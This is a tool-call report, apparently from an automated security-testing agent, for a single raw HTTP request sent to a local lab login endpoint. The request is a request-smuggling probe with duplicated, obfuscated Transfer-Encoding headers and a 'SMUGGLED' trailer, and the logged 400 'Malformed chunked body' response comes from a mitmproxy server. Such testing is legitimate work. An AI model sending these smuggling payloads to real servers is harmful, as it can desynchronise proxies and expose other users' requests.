# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: hrs_te_te_32852_login
- **Call ID**: 3KqkEpaMbrKQmB8OolSvjmHr8uN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
packet: |-
    POST /login HTTP/1.1
    Host: 127.0.0.1:32852
    Content-Type: application/x-www-form-urlencoded
    Transfer-Encoding: chunked
    Transfer-Encoding: cow

    0

    SMUGGLED
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32852/login (https=false)
[info] request packet (167 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:32852
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked
Transfer-Encoding: cow

0

SMUGGLEDSMUGGLED
[info] remote 127.0.0.1:32852 is open
[info] dns: 220ns, connect: 210.372µs, server: 7.957011ms, total: 10.316033ms
[info] response: HTTP/1.1 400 Bad Request (body size: 259)
[info] request packet [size:167] saved to /home/djx/yakit-projects/temp/http-request-949031559.txt
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-3352571304.txt
[info] response packet (377 bytes):
HTTP/1.1 400 Bad Request
Server: mitmproxy 6.0.2
Connection: close
Content-Type: text/html
Content-Length: 259

<html>
            <head>
                <title>400 Bad Request</title>
            </head>
            <body>
            <h1>400 Bad Request</h1>
            <p>HttpSyntaxException(&#x27;Malformed chunked body&#x27;)</p>
            </body>
        </html>
``````````

## STDERR

(empty)
